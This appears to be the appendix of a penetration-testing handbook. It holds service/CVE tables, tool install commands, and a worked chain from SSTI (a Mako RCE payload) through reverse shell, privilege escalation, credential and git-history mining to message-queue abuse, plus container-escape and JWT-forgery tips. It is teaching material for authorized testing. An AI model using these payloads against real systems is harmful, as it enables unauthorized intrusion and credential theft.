| 8888 | Jupyter | /api/kernels |
| 9000 | Portainer/PHP-FPM | admin, CVE-2019-11043 |
| 9042 | Cassandra | cqlsh without auth |
| 9200 | Elasticsearch | indices |
| 9300 | Elasticsearch | transport |
| 10000 | Webmin | CVE-2019-15107 |
| 10250 | Kubelet | /run |
| 11211 | Memcached | stats/items |
| 27017 | MongoDB | no auth |
| 50000 | Jenkins Agent | |

## 19.6 F. Wordlists and auxiliary tools

```bash
# Kali standard routes
/usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
/usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt
/usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt
/usr/share/seclists/Usernames/xato-net-10-million-usernames.txt
/usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt.tar.gz
/usr/share/seclists/Passwords/Common-Credentials/10-million-password-list-top-1000000.txt
/usr/share/wordlists/rockyou.txt

# Creating a dedicated wordlist from the site
cewl -d 3 -m 5 -w custom.txt http://$IP
# Company/user name combination
username-anarchy -i names.txt
```

## 19.7 G. Installation of tools

```bash
# Debian/Kali
sudo apt update && sudo apt install -y nmap ffuf gobuster feroxbuster sqlmap hydra john hashcat \
  smbclient enum4linux-ng ldap-utils snmp snmp-mibs-downloader nfs-common rdesktop freerdp2-x11 \
  python3-pip pipx golang-go bloodhound.py

# Python
pipx install impacket
pipx install certipy-ad
pipx install netexec
pipx install pacu
pipx install coercer
pipx install ldapdomaindump
pipx install windapsearch

# Go
go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest
go install github.com/projectdiscovery/katana/cmd/katana@latest
go install github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest

# From GitHub
git clone https://github.com/carlospolop/PEASS-ng
git clone https://github.com/Flangvik/SharpCollection
git clone https://github.com/BloodHoundAD/BloodHound
git clone https://github.com/fortra/impacket
```

## 19.8 H. Additional tools and testing environment

| Category | Tools | Application |
|---|---|---|
| Enumeration | `nmap`, `ffuf`, `gobuster`, `feroxbuster`, `masscan` | Discover port, route and vhost |
| API | `postman`, `swagger-editor`, `kiterunner`, `graphql-cop` | Test and discover endpoint |
| SSTI | `tplmap` | Automatic detection and operation |
| Shell | `nc`, `socat`, `rlwrap`, `pwncat-cs` | Stable Shell and TTY |
| PrivEsc | `linpeas`, `winpeas`, `pspy`, `linux-exploit-suggester`, `linux-smart-enumeration` | Automatic counting |
| Git | `gitleaks`, `trufflehog`, `git-dumper`, `gitrob` | Secret extraction from history |
| Container | `deepce`, `amicontained`, `cdk`, `peirates` | Count and escape from the container |
| JWT | `jwt_tool`, `hashcat -m 16500`, `jwt-cracker` | Token analysis and forgery |
| MQ | `rabbitmqadmin`, `pika`, `redis-cli`, `amqp-utils` | Interacting with message queues |
| Web fuzz | `arjun`, `paramspider`, `x8` | Hidden parameter discovery |
| Proxy | `Burp Suite`, `ZAP`, `mitmproxy` | Analyze and replay the request |

```bash
# Quick installation of Go and Python tools
pipx install pwncat-cs
pipx install arjun
pipx install graphql-cop
go install github.com/projectdiscovery/katana/cmd/katana@latest
go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest
go install github.com/ffuf/ffuf/v2@latest
```

## 19.9 I. Case study — the complete chain from SPA to root

A recurring pattern often seen in modern application evaluation: a SPA/Vue on a web port, an API behind it, and internal services on a container network.

```text
[1] nmap -sC -sV -p- $TARGET
       ↳ 22/ssh, 80/http, 3000/app

[2] curl http://$TARGET/ | grep -o 'src="[^"]*\.js"'
       ↳ /assets/index-XXXX.js (Vue + axios)

[3] grep -oE '"/api[^"]*"' index.js
       ↳ /api/v1/auth/login, /api/v1/auth/refresh, /api/v1/friendships/summary

[4] Test /openapi.json and /swagger.json
       ↳ Complete list of endpoints + schema

[5] Registration and login → access_token + refresh_token
       ↳ decode payload: {"sub":"65","type":"refresh"}

[6] Checking the Content-Type of the /friendships/summary response
       ↳ text/html from an API → SSTI candidate

[7] Injection in profile fields (username, firstName, ...)
       ↳ ${7*7} → 49 ⇒ Mako confirmed

[8] ${__import__('os').popen('id').read()} → RCE

[9] reverse shell with base64 → Stable shell + TTY

[10] linpeas / sudo -V / SUID → CVE or misconfig → root

[11] Hunting credentials in /root and .env → Git token, RabbitMQ token

[12] Git History Mining on internal repository → tasks.py and more keys

[13] API Abuse with token (refresh → access, IDOR) → Admin access

[14] Container subnet scanning → 172.x.x.6:15672 (RabbitMQ)

[15] subscribe on Redis → publish Celery's message → reading env
```

```bash
# Summary of the key commands of this chain
curl -s http://$TARGET/ | grep -o 'src="[^"]*\.js"' | cut -d'"' -f2
grep -oE '"/api[^"]*"' index.js | sort -u
curl -s http://$TARGET/openapi.json | jq -r '.paths | keys[]'
curl -s -X POST http://$TARGET/api/v1/auth/register -H 'Content-Type: application/json' \
  -d '{"username":"t1","password":"Passw0rd!","firstName":"${7*7}"}'
curl -s http://$TARGET/api/v1/profile -H "Authorization: Bearer $TOKEN"
sudo -V | head -1
find / -type d -name ".git" 2>/dev/null
git log --all --full-history -- .env
hostname -I && ip route
python3 -c "..."   # Container subnet scan
curl -s -u "$MQ_USER:$MQ_PASS" http://$RABBIT:15672/api/queues/%2F | jq
```

| Stage | Success signal | Common mistake |
|---|---|---|
| JS analysis | `/api/v1` route found | Read only HTML |
| OpenAPI | `200` on `openapi.json` | Guessing the paths instead of reading the spec |
| SSTI | `49` is back | Test in a field that doesn't render |
| RCE | Output `id` | Forgetting base64 in payload |
| Privesc | `uid=0` | Not testing the CVE of the sudo version |
| Git mining | Token removed in commit | Only `git log --oneline` |
| MQ | `{"routed":true}` | Subscribe after publish |

## 19.10 J. Quick Decision Table (Find → Action)

| You found                     | Go to            | The main tool                     |
| ----------------------------- | ---------------- | --------------------------------- |
| `openapi.json`                | API analysis     | `jq .paths`                       |
| `text/html` from an API       | SSTI             | `{{7*7}}` / `${7*7}`              |
| SSTI confirmed                | RCE              | `os.popen` + reverse shell        |
| you got sehll                 | PrivEsc          | `sudo -V`, `uname -a`, SUID       |
| The file containing the token | API Abuse        | `curl -H "Authorization: Bearer"` |
| Git repository                | History Mining   | `git log --all`, `gitleaks`       |
| Internal service              | Pivot            | Subnet scan                       |
| RabbitMQ + Redis              | MQ Exploit       | subscribe + publish               |
| `JWT_SECRET_KEY` in env       | JWT forgery      | `jwt.encode(..., HS256)`          |
| `docker.sock` or `:2375`      | Escape           | `docker run -v /:/host`           |
| `.env` with `DB_*`            | Database         | `psql` / `mysql`                  |
| `id_rsa`                      | lateral movement | `ssh -i`                          |

## 19.11 K. Ten Golden Rules

1. **Don't ignore Content-Type.** HTML served by an API means a template engine is in play.
2. **Test each input field separately.** One field is escaped, the other is not.
3. **Base64 the reverse shell payload.** Special characters break it.
4. **Use `bash`, not `sh`.** `dash` does not support `/dev/tcp`.
5. **End the payload URL with a `&`.** Otherwise, curl will hang until the end of the response.
6. **Search full Git history.** Deleted file lives in old blobs.
7. **Convert refresh token to access.** Don't assume it's a universal token.
8. **Scan container subnet.** `localhost` inside a container is not the host.
9. **Subscribe before trigger.** The published message is not saved in the channel.
10. **Check `consumers`.** Existence of queue does not mean worker is alive.


